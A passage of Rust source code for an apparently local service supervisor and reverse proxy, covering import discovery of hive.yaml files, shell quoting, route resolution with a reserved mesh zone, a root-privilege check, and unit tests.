    }
    let mut out = String::from("adi-");
    out.extend(service.chars().map(|c| {
        if c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | '-') {
            c
        } else {
            '-'
        }
    }));
    out
}

/// Resolve the host side of a `host:container[:mode]` bind mount against `base_dir`: a relative
/// path (starts with `.` or contains a `/`) is joined onto `base_dir`; an absolute path and a
/// named volume (no separator) are left as-is. A string with no `:` (no container target) is
/// passed through untouched.
fn resolve_volume(base_dir: &Path, volume: &str) -> String {
    let Some((host, rest)) = volume.split_once(':') else {
        return volume.to_string();
    };
    let looks_like_path = host.starts_with('.') || host.contains('/');
    if !looks_like_path {
        return volume.to_string();
    }
    // A leading `./` is just "here" — drop it so the joined path stays clean (`/base/site`, not
    // `/base/./site`); both are equivalent to Docker, but the tidy form is what shows in logs.
    let host = host.strip_prefix("./").unwrap_or(host);
    let path = Path::new(host);
    let resolved = if path.is_absolute() {
        host.to_string()
    } else {
        base_dir.join(path).to_string_lossy().into_owned()
    };
    format!("{resolved}:{rest}")
}

/// Quote a value for safe interpolation into an `sh -c` command line. Values made only of a small
/// safe set are passed through bare; anything else is single-quoted, with embedded single quotes
/// escaped the POSIX way (`'\''`). An empty string becomes `''`.
fn shell_quote(value: &str) -> String {
    const SAFE: &str = "-_./=:@%+,";
    if value.is_empty() {
        return "''".to_string();
    }
    if value
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || SAFE.contains(c))
    {
        return value.to_string();
    }
    format!("'{}'", value.replace('\'', r"'\''"))
}

/// Substitute `{{ runtime.port.<key> }}` placeholders with the named port; unknown/malformed left verbatim.
fn expand_templates(input: &str, ports: &BTreeMap<String, u16>) -> String {
    let mut out = String::with_capacity(input.len());
    let mut rest = input;
    while let Some(open) = rest.find("{{") {
        out.push_str(&rest[..open]);
        let after = &rest[open + 2..];
        let Some(close) = after.find("}}") else {
            out.push_str("{{");
            rest = after;
            break;
        };
        let inner = after[..close].trim();
        if let Some(port) = inner
            .strip_prefix("runtime.port.")
            .and_then(|key| ports.get(key.trim()))
        {
            out.push_str(&port.to_string());
        } else {
            out.push_str("{{");
            out.push_str(&after[..close]);
            out.push_str("}}");
        }
        rest = &after[close + 2..];
    }
    out.push_str(rest);
    out
}

// MARK: imports — fan every project's hive.yaml into one front door

/// Substitute config variables in an import pattern: `$ADI_PROJECTS_DIR` and
/// `$ADI_DASHBOARDS_DIR` (the projects / dashboards module dirs, honoring `$ADI_DIR`), and `$HOME`.
fn expand_vars(pattern: &str) -> String {
    let cfg = adi_config::Config::open();
    let projects = cfg.projects_dir().to_string_lossy().into_owned();
    let dashboards = cfg
        .module("dashboards")
        .dir()
        .to_string_lossy()
        .into_owned();
    let mut out = pattern
        .replace("$ADI_PROJECTS_DIR", &projects)
        .replace("$ADI_DASHBOARDS_DIR", &dashboards);
    if let Some(home) = std::env::var_os("HOME") {
        out = out.replace("$HOME", &home.to_string_lossy());
    }
    out
}

/// How long a `**` pattern's resolved file list is reused before the tree is walked again.
///
/// Discovery and re-reading are two different questions on two different clocks. *Which* hive.yaml
/// files exist changes when someone adds a project — rarely. What is *in* them changes whenever a
/// service is edited, and the caller re-reads every one of them on its own tick, so that stays as
/// responsive as it ever was.
///
/// Walking the tree is inherently proportional to the tree, and the tree is not ours: a dashboard
/// legitimately kept 17 000 directories of records under its `backend/`, and the reload tick ran
/// every 3 seconds, so *rediscovery alone* cost ~14 000 directory reads a second across two hives —
/// to re-learn a twelve-item list. Pruning build output (see [`PRUNED_DIRS`]) cut half of it; only
/// asking less often removes the rest.
///
/// The cost of the cache is the only thing it delays: a hive.yaml that appears on disk is imported
/// within this window rather than within one tick.
const IMPORT_DISCOVERY_TTL: Duration = Duration::from_secs(60);

/// What an import pattern last resolved to.
#[derive(Debug, Clone)]
struct Discovered {
    at: Instant,
    files: Vec<PathBuf>,
    /// What cut that pass short, if anything did. See [`Pass`].
    failing: Option<String>,
}

/// What every import pattern last resolved to: what a `**` pattern is answered from between walks,
/// and what any pattern falls back on when a pass is cut short. Keyed by the expanded pattern, so
/// two hives in one process (or a config that imports two roots) never share an entry.
static IMPORT_CACHE: LazyLock<Mutex<HashMap<String, Discovered>>> =
    LazyLock::new(|| Mutex::new(HashMap::new()));

/// Whether an error says that nothing is at a path, as opposed to saying nothing about it.
fn says_gone(error: &std::io::Error) -> bool {
    use std::io::ErrorKind::{NotADirectory, NotFound};
    matches!(error.kind(), NotFound | NotADirectory)
}

/// Whether nothing is at `path` any more. A failure to find out is not a yes.
fn is_gone(path: &Path) -> bool {
    std::fs::metadata(path).is_err_and(|e| says_gone(&e))
}

/// One pass of import discovery, and the first path it could not look at.
///
/// With such a path the pass is *partial*: a file it did not find may still be there. Listing a
/// directory takes a descriptor, so a process that has run out of them finds every directory empty
/// — which, taken at its word, is every project deleted at once.
#[derive(Debug, Default)]
struct Pass {
    cut_short: OnceCell<String>,
}

impl Pass {
    /// Note that `path` could not be looked at — unless it is simply not there, which is an answer.
    fn missed(&self, path: &Path, error: &std::io::Error) {
        if !says_gone(error) {
            self.cut_short
                .get_or_init(|| format!("{}: {error}", path.display()));
        }
    }

    /// The entries of `dir`.
    fn list(&self, dir: &Path) -> impl Iterator<Item = std::fs::DirEntry> {
        let missed = move |error: std::io::Error| self.missed(dir, &error);
        std::fs::read_dir(dir)
            .map_err(missed)
            .into_iter()
            .flatten()
            .filter_map(move |entry| entry.map_err(missed).ok())
    }

    /// Whether what is at `path` is `wanted`. No, and noted, when that cannot be told.
    fn check(&self, path: &Path, wanted: impl FnOnce(&std::fs::Metadata) -> bool) -> bool {
        match std::fs::metadata(path) {
            Ok(meta) => wanted(&meta),
            Err(error) => {
                self.missed(path, &error);
                false
            }
        }
    }

    /// Whether a directory entry is a directory, following a symlink but nothing else.
    ///
    /// `file_type` is answered by the directory entry itself on Unix, so the common case costs no
    /// `stat` — the syscall that dominated the import walk's profile. A symlink is the one case
    /// that still needs one, because a project may legitimately be linked into the projects dir.
    fn entry_is_dir(&self, entry: &std::fs::DirEntry) -> bool {
        match entry.file_type() {
            Ok(kind) if !kind.is_symlink() => kind.is_dir(),
            _ => self.check(&entry.path(), std::fs::Metadata::is_dir),
        }
    }
}

/// Expand a pattern whose wildcards are single `*` segments, each standing for exactly **one**
/// directory level.
///
/// This is the bounded form, and the one the generated configs use. A hive.yaml has a fixed home —
/// `<root>/<id>/.adi/hive.yaml` — so searching for it buys nothing and costs everything: the cost
/// here is the number of entries at each named level, and no part of it grows with what a project
/// happens to keep inside itself.
///
/// Only a whole segment may be `*`; a partial wildcard (`proj-*`) is not supported, and says so
/// rather than silently matching nothing.
fn expand_star_pattern(pattern: &str, pass: &Pass) -> Vec<PathBuf> {
    let root = if pattern.starts_with('/') { "/" } else { "" };
    let mut heads = vec![PathBuf::from(root)];
    for segment in pattern.split('/').filter(|s| !s.is_empty()) {
        if segment == "*" {
            heads = heads
                .iter()
                .flat_map(|dir| pass.list(dir))
                .filter(|entry| pass.entry_is_dir(entry))
                .map(|entry| entry.path())
                .collect();
        } else {
            if segment.contains('*') {
                warn!(
                    segment,
                    pattern, "a partial wildcard is not supported; use a whole `*` segment"
                );
                return Vec::new();
            }
            for head in &mut heads {
                head.push(segment);
            }
        }
    }
    // Only the files: a `*` level can land on a directory that has no such config in it.
    heads.retain(|p| pass.check(p, std::fs::Metadata::is_file));
    heads
}

/// Resolve an import pattern to concrete files. Three forms:
///
/// * `<base>/*/…/<filename>` — each `*` is exactly one directory level. Bounded and predictable;
///   this is what the generated configs use. See [`expand_star_pattern`].
/// * `<base>/**/<filename>` — walk `<base>` recursively. Kept for configs written before the
///   bounded form, and correspondingly defensive: [`PRUNED_DIRS`] keeps it out of build output and
///   its result is cached for [`IMPORT_DISCOVERY_TTL`], because the walk is proportional to a tree
///   that is not ours to bound.
/// * a plain path — included if it exists.
///
/// A pass that was cut short (see [`Pass`]) can add to what the pattern last resolved to, and takes
/// away only the files that are certainly gone.
fn find_imports(pattern: &str) -> Vec<PathBuf> {
    let recursive = pattern.split_once("/**/");
    let last = IMPORT_CACHE
        .lock()
        .unwrap_or_else(PoisonError::into_inner)
        .get(pattern)
        .cloned();
    if recursive.is_some()
        && let Some(last) = &last
        && last.at.elapsed() < IMPORT_DISCOVERY_TTL
    {
        return last.files.clone();
    }

    let pass = Pass::default();
    let mut files = Vec::new();
    if let Some((base, filename)) = recursive {
        walk_collect(Path::new(base), filename, &mut files, &pass);
    } else if pattern.contains('*') {
        files = expand_star_pattern(pattern, &pass);
    } else if pass.check(Path::new(pattern), |_| true) {
        files.push(PathBuf::from(pattern));
    }

    let failing = pass.cut_short.into_inner();
    let (known, was_failing) = last
        .map(|last| (last.files, last.failing))
        .unwrap_or_default();
    if failing.is_some() {
        files.extend(known.into_iter().filter(|file| !is_gone(file)));
    }
    files.sort();
    files.dedup();

    // What is handed out is what is remembered, partial or not. Remembering only complete passes
    // would leave nothing to fall back on wherever one directory can never be listed.
    IMPORT_CACHE
        .lock()
        .unwrap_or_else(PoisonError::into_inner)
        .insert(
            pattern.to_string(),
            Discovered {
                at: Instant::now(),
                files: files.clone(),
                failing: failing.clone(),
            },
        );
    if failing != was_failing {
        if let Some(error) = failing {
            warn!(pattern, %error, "import discovery was cut short; keeping the imports already known");
        } else {
            info!(pattern, "import discovery complete again");
        }
    }
    files
}

/// Directory names the import walk never descends into.
///
/// A hive.yaml lives at a project's root or in its `.adi/` dir — never inside build output or a
/// vendored dependency tree. Descending anyway is not merely wasted work: one `target/debug/deps`
/// in this very repo reached 562 000 files, and this walk runs on **every** reload tick (see
/// `RELOAD_INTERVAL`), so an unpruned walk keeps a core busy in `stat` forever and starves every
/// other build on the machine of filesystem metadata — a `cargo` invocation that has to list a
/// directory of that size went from 0.08s to 141s while two hives were walking it.
///
/// Hidden directories are deliberately *not* skipped wholesale: `.adi` is exactly where a
/// project's hive.yaml lives.
const PRUNED_DIRS: [&str; 7] = [
    "target",
    "node_modules",
    ".git",
    "dist",
    ".venv",
    "__pycache__",
    ".next",
];

/// Recursively collect files named `filename` under `dir`, skipping [`PRUNED_DIRS`].
fn walk_collect(dir: &Path, filename: &str, out: &mut Vec<PathBuf>, pass: &Pass) {
    for entry in pass.list(dir) {
        let name = entry.file_name();
        if pass.entry_is_dir(&entry) {
            if PRUNED_DIRS.iter().any(|pruned| name == *pruned) {
                continue;
            }
            walk_collect(&entry.path(), filename, out, pass);
        } else if name == *filename {
            out.push(entry.path());
        }
    }
}

/// The namespace for an imported hive's services: the project id from
/// `.../<project>/.adi/hive.yaml`, else the file's parent dir name, else `import`.
/// The directory an imported hive's runners resolve their relative paths against: the project /
/// dashboard **root**. A hive.yaml at `<root>/.adi/hive.yaml` has its runners' `working_dir` (e.g.
/// `workspaces/main`) relative to `<root>`, not the `.adi` dir — so a trailing `.adi` is stripped
/// (mirroring [`import_namespace`]). Otherwise the file's own directory is used. This is the same
/// base adi-app resolves against, so a service starts the same whether the supervisor or adi-app
/// launched it.
fn import_base_dir(file: &Path) -> Option<PathBuf> {
    let parent = file.parent()?;
    if parent.file_name().is_some_and(|n| n == ".adi") {
        Some(parent.parent().unwrap_or(parent).to_path_buf())
    } else {
        Some(parent.to_path_buf())
    }
}

fn import_namespace(file: &Path) -> String {
    let parent = file.parent();
    let ns = if parent
        .and_then(Path::file_name)
        .is_some_and(|n| n == ".adi")
    {
        parent.and_then(Path::parent).and_then(Path::file_name)
    } else {
        parent.and_then(Path::file_name)
    };
    ns.map_or_else(
        || "import".to_string(),
        |n| n.to_string_lossy().into_owned(),
    )
}

/// Every import file, as it last parsed. By path alone: what depends on the hive that imports it,
/// such as whether its runners are dropped, is applied as the file is merged, after this.
static IMPORTED: LastReads<PathBuf, Hive> = Mutex::new(BTreeMap::new());

/// What the import at `file` declares or, while it cannot be read, what it last declared. `None`
/// when it has never been read here, and when it is gone: deleting an import is an edit, and
/// emptying one is not (see [`Hive::parse_nonempty`]).
fn import_or_last(file: &Path) -> Option<Hive> {
    let read = Hive::parse_nonempty(file).map_err(|e| format!("{e:#}"));
    if read.is_err() && is_gone(file) {
        return None;
    }
    or_last_good(&IMPORTED, file.to_path_buf(), read, |error, last| {
        let file = file.display();
        match (error, last) {
            (None, _) => info!(%file, "import readable again"),
            (Some(error), Some(_)) => {
                warn!(%file, %error, "could not read an import; keeping the services it last declared");
            }
            (Some(error), None) => warn!(%file, %error, "skipping unreadable import"),
        }
    })
}

/// Drop what is remembered of imports that are gone, so that a broken file written later to a
/// deleted project's path has nothing to bring back.
fn forget_deleted_imports() {
    IMPORTED
        .lock()
        .unwrap_or_else(PoisonError::into_inner)
        .retain(|file, _| !is_gone(file));
}

/// Whether this hive runs as root — i.e. is the machine front door, which routes services but
/// must never spawn a process for one, its own or an imported one (see [`Hive::runners_for`]).
///
/// Deliberately an effective-uid check rather than `$USER`/`$HOME`: the front-door `LaunchDaemon`
/// runs as root while still setting `HOME` to the login user, so the environment does not
/// distinguish the two.
#[cfg(unix)]
fn running_as_root() -> bool {
    // SAFETY: POSIX `geteuid` takes no arguments, cannot fail, and reads no caller memory.
    // Declared inline to keep adi-hive free of a `libc` dependency for this single call.
    #[allow(unsafe_code)]
    unsafe {
        unsafe extern "C" {
            fn geteuid() -> u32;
        }
        geteuid() == 0
    }
}

/// Windows has no root front door: the `.adi` front door runs as an ordinary per-user scheduled
/// task (see `adi-core`'s `dns` service), so the "am I the privileged daemon?" distinction that
/// gates route-only behavior never applies here.
#[cfg(not(unix))]
fn running_as_root() -> bool {
    false
}

/// Whether two paths point at the same file (canonicalized), so a hive never imports itself.
fn same_file(a: &Path, b: &Path) -> bool {
    match (std::fs::canonicalize(a), std::fs::canonicalize(b)) {
        (Ok(x), Ok(y)) => x == y,
        _ => a == b,
    }
}

// MARK: resolution — from the parsed spec to what the daemon runs

/// One routing rule the proxy enforces: `Host: host` (optionally under `path`) → `upstream`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ResolvedRoute {
    /// The service this route belongs to, keyed as the config keys it (`<project>/<service>` for
    /// an imported one). It travels with the route because the front door has to be able to name
    /// the service a request just woke — see [`crate::demand`].
    pub service: String,
    pub host: String,
    /// The path prefix this route claims on `host`, already normalised by [`path_prefix`].
    /// `None` is the host's fallback route — the shape every pre-`proxy.path` config has.
    pub path: Option<String>,
    pub upstream: SocketAddr,
}

/// Everything the daemon needs, derived from the spec: binds, routes, and skipped services.
#[derive(Debug, Clone)]
pub struct Resolved {
    pub binds: Vec<SocketAddr>,
    /// TLS binds, verbatim from the config — never defaulted. HTTPS is opt-in: inventing a 443
    /// listener for a hive that didn't ask for one would try to take a privileged port on every
    /// unprivileged dev run.
    pub tls_binds: Vec<SocketAddr>,
    pub routes: Vec<ResolvedRoute>,
    /// Where `*.n.adi` goes, if anywhere. See [`ProxyBinds::mesh_gateway`].
    pub mesh_gateway: Option<SocketAddr>,
    /// Paired node petnames, for the TLS leaf only. See [`ProxyBinds::mesh_nodes`].
    pub mesh_nodes: Vec<String>,
    pub skipped: Vec<String>,
}

/// The comparable form of a `Host` header value: lowercased, without the optional `:port` and
/// without the trailing root dot a resolver-literal name may carry. Both a config's `proxy.host`
/// and a request's `Host` go through this, so the two are compared in the same shape.
#[must_use]
pub fn host_key(host: &str) -> String {
    let host = host.trim();
    let host = host.split(':').next().unwrap_or(host);
    host.trim_end_matches('.').to_ascii_lowercase()
}

/// Whether this hostname lives in the reserved [`MESH_ZONE`] — i.e. names a service on a *remote*
/// node rather than anything on this machine.
#[must_use]
pub fn is_mesh_host(host: &str) -> bool {
    let key = host_key(host);
    key == MESH_ZONE || key.ends_with(MESH_SUFFIX)
}

/// The node label out of `<service>.<node>.n.adi`, for the error page that has to name it — the
/// last label before the zone, so a service that is itself several labels (`app.nosh`) still
/// names its node. The front door deliberately learns nothing else from the name: which peer key
/// a node maps to, and which service it exposes, are the gateway's business.
#[must_use]
pub fn mesh_node(host: &str) -> Option<String> {
    let key = host_key(host);
    let head = key.strip_suffix(MESH_SUFFIX)?;
    let node = head.rsplit('.').next().unwrap_or(head);
    (!node.is_empty()).then(|| node.to_string())
}

/// Normalise a configured `proxy.path` into the prefix the router matches on: `None` (this route
/// is the host's fallback) or a `/`-rooted prefix with no trailing slash, so `/api`, `/api/` and
/// `api` all describe the same claim. `/` normalises to `None` — a prefix that matches every path
/// *is* the fallback, and saying so once here keeps the matcher from having to special-case it.
#[must_use]
pub fn path_prefix(raw: Option<&str>) -> Option<String> {
    let trimmed = raw?.trim().trim_end_matches('/');
    if trimmed.is_empty() {
        return None;
    }
    Some(if trimmed.starts_with('/') {
        trimmed.to_string()
    } else {
        format!("/{trimmed}")
    })
}

/// The name a route goes by **between processes**: its host, plus the prefix it claims on that host
/// when it claims one — `nosh.adi`, `nosh.adi/api`.
///
/// Both halves are normalised on the way in ([`host_key`], [`path_prefix`]), so a config that
/// writes `NOSH.adi` and `api/` produces the key a request for `nosh.adi/api/things` produces. It
/// names a *route* rather than a service because that is what a request lands on, and because a
/// service key repeats across imported projects while a route cannot: two services on one host must
/// claim different prefixes or one of them is unreachable. See [`crate::shared`].
#[must_use]
pub fn route_key(host: &str, path: Option<&str>) -> String {
    let host = host_key(host);
    match path_prefix(path) {
        Some(prefix) => format!("{host}{prefix}"),
        None => host,
    }
}

impl Hive {
    /// Load a hive.yaml and fan in every service reachable through its `imports`, so one hive can
    /// front-door an entire machine.
    ///
    /// # Errors
    /// Fails only on *this* file: unreadable, or not valid hive YAML. An import that is either, or
    /// empty, is logged, and stands as it was last read by this process, or is skipped if it never
    /// was — one broken project must not take the whole front door down with it, and one failed
    /// read must not take the project down.
    pub fn load(path: &Path) -> anyhow::Result<Self> {
        let mut hive = Self::parse_file(path)?;
        hive.apply_imports(path);
        Ok(hive)
    }

    /// [`Self::load`], for a hive that already runs on what the file said before.
    ///
    /// The difference is an empty file. A hive may be started on one, and then serves nothing. Once
    /// it runs, an empty file is a save caught halfway or one that failed, and going by it would
    /// stop everything.
    ///
    /// # Errors
    /// Where [`Self::load`] fails, and while the file is empty. The caller keeps what it has.
    pub fn reload(path: &Path) -> anyhow::Result<Self> {
        let mut hive = Self::parse_nonempty(path)?;
        hive.apply_imports(path);
        Ok(hive)
    }

    /// This file alone, with no import expansion — so the caller pays one read instead of a walk
    /// of every imported project.
    ///
    /// It exists for questions that are answered by the top-level file and nothing else. The bind
    /// addresses are the one that matters: [`merge_import`](Self::merge_import) merges *services*,
    /// so an import can never contribute an address, which lets a caller settle "is another
    /// instance already serving these?" before committing to the expensive load.
    ///
    /// # Errors
    /// Unreadable, or not valid hive YAML.
    pub fn parse_no_imports(path: &Path) -> anyhow::Result<Self> {
        Self::parse_file(path)
    }

    /// Parse a single hive.yaml with no import expansion.
    fn parse_file(path: &Path) -> anyhow::Result<Self> {
        Self::parse(path, &Self::read_file(path)?)
    }

    /// [`Self::parse_file`], for a file whose services may be running: an empty one is an error.
    ///
    /// A save that writes in place empties the file before it writes, so a read can find nothing
    /// there, and a save that fails on a full disk can leave it that way. That still parses, as a
    /// map with no keys, and so passes for an edit that removes every service. An edit that does
    /// mean that has `services: {}` to say it with.
    fn parse_nonempty(path: &Path) -> anyhow::Result<Self> {
        let raw = Self::read_file(path)?;
        anyhow::ensure!(
            !raw.trim().is_empty(),
            "config file {} is empty; to declare no services, write `services: {{}}`",
            path.display()
        );
        Self::parse(path, &raw)
    }

    fn read_file(path: &Path) -> anyhow::Result<String> {
        std::fs::read_to_string(path)
            .with_context(|| format!("reading config file {}", path.display()))
    }

    /// Parse the text of the hive.yaml at `path`: rewrite ``bash`…` `` port commands into valid
    /// YAML placeholders, then parse with the command table installed so port fields run their
    /// commands on read.
    fn parse(path: &Path, raw: &str) -> anyhow::Result<Self> {
        let (yaml, commands) = adi_ports_manager::preprocess(raw);
        let hive: Self =
            adi_ports_manager::with_commands(commands, || serde_yaml_ng::from_str(&yaml))
                .with_context(|| format!("parsing config file {}", path.display()))?;
        Ok(hive)
    }

    /// Expand each `imports` glob and merge the matched hive.yaml files' services in, keyed
    /// `<project>/<service>`.
    ///
    /// A **root** hive keeps only the routes and drops every imported runner, so the machine
    /// front door never spawns user processes. An **unprivileged** hive keeps them, so a
    /// per-user supervisor can import the same files and actually run those services. Both
    /// resolve identical service keys, so the ports manager hands each side the same port.
    ///
    /// This is only half of what root means, and the smaller half: [`Self::runners_for`] is what
    /// stops a root hive launching the **top-level** services of the user-writable file it was
    /// pointed at. Dropping the runner here as well keeps an imported service's shape honest for
    /// anything that reads `services` directly rather than going through `runners`.
    ///
    /// Best-effort: an unreadable or unparsable import is never fatal (see [`import_or_last`]).
    fn apply_imports(&mut self, base: &Path) {
        // The declared intent wins; root still implies it, so a config that predates the key
        // behaves exactly as before.
        let strip_runners = self.proxy.routes_only || running_as_root();
        let patterns = std::mem::take(&mut self.imports);
        for pattern in patterns {
            for file in find_imports(&expand_vars(&pattern)) {
                if same_file(&file, base) {
                    continue;
                }
                let Some(child) = import_or_last(&file) else {
                    continue;
                };
                // Imported services resolve their relative paths against their project root
                // (the dir that holds `.adi/`) — the same base adi-app uses, not this
                // importer's base_dir. See [`import_base_dir`].
                self.merge_import(
                    child,
                    &import_namespace(&file),
                    strip_runners,
                    import_base_dir(&file).as_deref(),
                );
            }
        }
        forget_deleted_imports();
    }

    /// Merge one imported hive's services under `ns`, dropping their runners when
    /// `strip_runners`. An already-present key wins, so a local service is never overridden.
    fn merge_import(&mut self, child: Self, ns: &str, strip_runners: bool, dir: Option<&Path>) {
        for (name, mut svc) in child.services {
            if strip_runners {
                svc.runner = None;
            }
            // Remember where this service came from, so its runner's relative paths resolve there.
            svc.base_dir = dir.map(Path::to_path_buf);
            self.services.entry(format!("{ns}/{name}")).or_insert(svc);
        }
    }

    #[must_use]
    pub fn resolve(&self) -> Resolved {
        let binds = if self.proxy.bind.is_empty() {
            default_bind()
        } else {
            self.proxy.bind.clone()
        };

        let mut routes = Vec::new();
        let mut skipped = Vec::new();
        for (name, svc) in &self.services {
            let Some(proxy) = &svc.proxy else {
                continue;
            };
            // `n.adi` belongs to remote nodes and to nothing else. Honouring a local claim on it
            // would let any imported project shadow a whole fleet's namespace, so the route is
            // dropped here rather than deprioritised in the router — the collision must be
            // impossible, not merely unlikely.
            if is_mesh_host(&proxy.host) {
                warn!(service = %name, host = %proxy.host,
                      "`{MESH_ZONE}` is reserved for remote nodes; refusing this route");
                skipped.push(format!(
                    "{name} (host {}): `{MESH_ZONE}` is reserved for remote nodes",
                    proxy.host
                ));
                continue;
            }
            match svc.http_port() {
                Some(port) => routes.push(ResolvedRoute {
                    service: name.clone(),
                    host: proxy.host.clone(),
                    path: path_prefix(proxy.path.as_deref()),
                    upstream: SocketAddr::new(UPSTREAM_IP, port),
                }),
                None => skipped.push(format!("{name} (host {}): no HTTP port", proxy.host)),
            }
        }
        Resolved {
            binds,
            tls_binds: self.proxy.tls_bind.clone(),
            routes,
            mesh_gateway: self.proxy.mesh_gateway,
            mesh_nodes: self.proxy.mesh_nodes.clone(),
            skipped,
        }
    }
}

fn default_bind() -> Vec<SocketAddr> {
    vec![SocketAddr::new(UPSTREAM_IP, 8080)]
}

/// The canonical config location `$HOME/$ADI_DIR/mono/hive/hive.yaml` (default `~/.adi/mono/hive/hive.yaml`).
/// The location comes from the shared [`adi_config`] store; hive owns the YAML format
/// and reads it as a raw file within the `hive` module.
#[must_use]
pub fn default_config_path() -> PathBuf {
    store_path(HIVE_CONFIG_FILE)
}

/// A file of the hive's own in the store: `$HOME/$ADI_DIR/mono/hive/<name>`.
///
/// The one location two hives can both name. A hive's *config* may be anywhere — this machine runs
/// one from `dns/` and another from `dashboards/` — so anything the two have to share (see
/// [`crate::shared`]) is resolved from the store rather than from "beside my own config", which is
/// precisely the thing neither of them can work out for the other.
#[must_use]
pub fn store_path(name: &str) -> PathBuf {
    adi_config::Config::open()
        .module(HIVE_MODULE)
        .raw_path(name)
}

#[cfg(test)]
mod tests {
    use super::*;

    const SAMPLE: &str = r#"
version: "1"

proxy:
  bind:
    - "127.0.0.1:80"
    - "127.0.0.1:8080"

services:
  frontend:
    proxy:
      host: app.test
      path: /
    rollout:
      type: recreate
      recreate:
        ports:
          http: 8010
    runner:
      type: script
      script:
        run: bun run dev
  backend:
    proxy:
      host: api.test
    rollout:
      recreate:
        ports:
          http: 8009
  postgres:
    rollout:
      recreate:
        ports:
          db: 8045
"#;

    #[test]
    fn resolves_proxy_binds_and_service_routes_from_a_full_hive_yaml() {
        let hive: Hive = serde_yaml_ng::from_str(SAMPLE).expect("hive.yaml parses");
        let r = hive.resolve();

        assert_eq!(
            r.binds,
            vec![
                "127.0.0.1:80".parse().unwrap(),
                "127.0.0.1:8080".parse().unwrap(),
            ]
        );

        let mut got: Vec<(String, String)> = r
            .routes
            .iter()
            .map(|route| (route.host.clone(), route.upstream.to_string()))
            .collect();
        got.sort();
        assert_eq!(
            got,
            vec![
                ("api.test".to_string(), "127.0.0.1:8009".to_string()),
                ("app.test".to_string(), "127.0.0.1:8010".to_string()),
            ]
        );

        assert!(r.skipped.is_empty(), "postgres is silently not-routed");
    }

    /// The shipped example is documentation, and documentation rots. Load it for real so a field
    /// renamed here can't leave the worked example describing a schema that no longer exists.
    #[test]
    fn the_worked_example_hive_yaml_still_parses_and_resolves() {
        let example = Path::new(env!("CARGO_MANIFEST_DIR")).join(HIVE_CONFIG_FILE);
        let hive = Hive::load(&example).expect("the example hive.yaml loads");
        let r = hive.resolve();
        // Against the platform constant, not a literal: the example is what an operator copies,
        // so if it drifts from the port adi-mesh actually binds, the copy silently 502s.
        assert_eq!(r.mesh_gateway, Some(adi_config::mesh_gateway_addr()));
        assert_eq!(r.mesh_nodes, vec!["laptop-b".to_string()]);
        assert!(r.skipped.is_empty(), "{:?}", r.skipped);
        let nosh: Vec<_> = r.routes.iter().filter(|x| x.host == "nosh.adi").collect();
        assert_eq!(nosh.len(), 2, "the one-origin dashboard is two routes");
        assert!(nosh.iter().any(|x| x.path.as_deref() == Some("/api")));
        assert!(nosh.iter().any(|x| x.path.is_none()));
    }

    #[test]
    fn a_service_path_becomes_a_normalised_route_prefix() {
        // One host, two services: the frontend owns it, the backend claims `/api` on it.
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  frontend:
    proxy: { host: nosh.adi }
    rollout: { recreate: { ports: { http: 8010 } } }
  backend:
    proxy: { host: nosh.adi, path: /api/ }
    rollout: { recreate: { ports: { http: 8011 } } }
",
        )
        .unwrap();
        let mut got: Vec<(String, Option<String>, u16)> = hive
            .resolve()
            .routes
            .into_iter()
            .map(|r| (r.host, r.path, r.upstream.port()))
            .collect();
        got.sort();
        assert_eq!(
            got,
            vec![
                ("nosh.adi".to_string(), None, 8010),
                ("nosh.adi".to_string(), Some("/api".to_string()), 8011),
            ]
        );
    }

    #[test]
    fn a_slash_path_is_the_host_fallback_just_like_no_path() {
        // Every config written before `proxy.path` did anything says `path: /`. It must stay the
        // plain host route, or those configs would change behaviour under the new matcher.
        assert_eq!(path_prefix(None), None);
        assert_eq!(path_prefix(Some("/")), None);
        assert_eq!(path_prefix(Some("   ")), None);
        assert_eq!(path_prefix(Some("/api")), Some("/api".to_string()));
        assert_eq!(path_prefix(Some("/api/")), Some("/api".to_string()));
        assert_eq!(path_prefix(Some("api")), Some("/api".to_string()));
        assert_eq!(path_prefix(Some(" /api/v1 ")), Some("/api/v1".to_string()));
    }

    #[test]
    fn a_service_may_not_claim_a_host_in_the_reserved_mesh_zone() {
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  impostor:
    proxy: { host: app.laptop-b.n.adi }
    rollout: { recreate: { ports: { http: 8010 } } }
  apex:
    proxy: { host: n.adi }
    rollout: { recreate: { ports: { http: 8011 } } }
  local:
    proxy: { host: app.adi }
    rollout: { recreate: { ports: { http: 8012 } } }
",
        )
        .unwrap();
        let r = hive.resolve();
        assert_eq!(
            r.routes.iter().map(|x| x.host.as_str()).collect::<Vec<_>>(),
            vec!["app.adi"],
            "only the local host is routable"
        );
        assert_eq!(r.skipped.len(), 2);
        assert!(
            r.skipped.iter().all(|s| s.contains("reserved")),
            "{:?}",
            r.skipped
        );
    }

    #[test]
    fn recognises_the_reserved_mesh_zone_and_reads_the_node_out_of_it() {
        assert!(is_mesh_host("nosh.laptop-b.n.adi"));
        assert!(is_mesh_host("NOSH.Laptop-B.N.ADI:443"));
        assert!(is_mesh_host("n.adi"));
        // A name that merely *contains* the labels is not in the zone.
        assert!(!is_mesh_host("app.adi"));
        assert!(!is_mesh_host("n.adi.example.com"));
        assert!(!is_mesh_host("notn.adi"));

        assert_eq!(
            mesh_node("nosh.laptop-b.n.adi").as_deref(),
            Some("laptop-b")
        );
        assert_eq!(mesh_node("laptop-b.n.adi").as_deref(), Some("laptop-b"));
        assert_eq!(mesh_node("a.b.laptop-b.n.adi").as_deref(), Some("laptop-b"));
        assert_eq!(mesh_node("n.adi"), None, "the zone apex names no node");
        assert_eq!(mesh_node("app.adi"), None);
    }

    #[test]
    fn the_mesh_gateway_and_node_list_are_read_from_the_proxy_block() {
        let hive: Hive = serde_yaml_ng::from_str(
            r#"
proxy:
  bind: ["127.0.0.1:8080"]
  mesh_gateway: "127.0.0.1:8099"
  mesh_nodes: [laptop-b, tower]
"#,
        )
        .unwrap();
        let r = hive.resolve();
        assert_eq!(r.mesh_gateway, "127.0.0.1:8099".parse().ok());
        assert_eq!(
            r.mesh_nodes,
            vec!["laptop-b".to_string(), "tower".to_string()]
        );

        // Absent by default — a hive that says nothing about the mesh has none.
        let bare = Hive::default().resolve();
        assert_eq!(bare.mesh_gateway, None);
        assert!(bare.mesh_nodes.is_empty());
    }

    #[test]
    fn ignores_unknown_hive_fields() {
        let hive: Hive = serde_yaml_ng::from_str(
            r#"
